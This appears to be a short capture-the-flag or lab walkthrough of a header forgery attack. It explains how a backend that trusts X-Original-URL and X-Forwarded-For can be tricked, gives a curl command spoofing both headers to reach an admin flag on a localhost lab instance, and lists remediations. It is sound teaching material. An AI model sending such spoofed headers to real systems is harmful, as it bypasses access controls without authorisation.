# Header Forgery & Proxy Bypass — Walkthrough

## Vulnerability Mechanics
The application mimics two common real-world flaws:
1. A perimeter rule rejects direct requests starting with `/admin`, yet the backend honors client-supplied `X-Original-URL` for routing.
2. The admin endpoint trusts `X-Forwarded-For: 127.0.0.1` without validating the immediate proxy peer.

## Exploitation Steps
Send a GET request to `/` with spoofed proxy headers:

```bash
curl -H "Host: <instance>.labs.localhost" \
     -H "X-Original-URL: /admin/flag" \
     -H "X-Forwarded-For: 127.0.0.1" \
     http://127.0.0.1:8080/
```

## Remediation
- Never trust `X-Original-URL` or `X-Rewrite-URL` from untrusted clients.
- Configure explicit trusted proxy IP allowlists before reading `X-Forwarded-For`, and authenticate admin routes using signed session tokens rather than source IP headers.
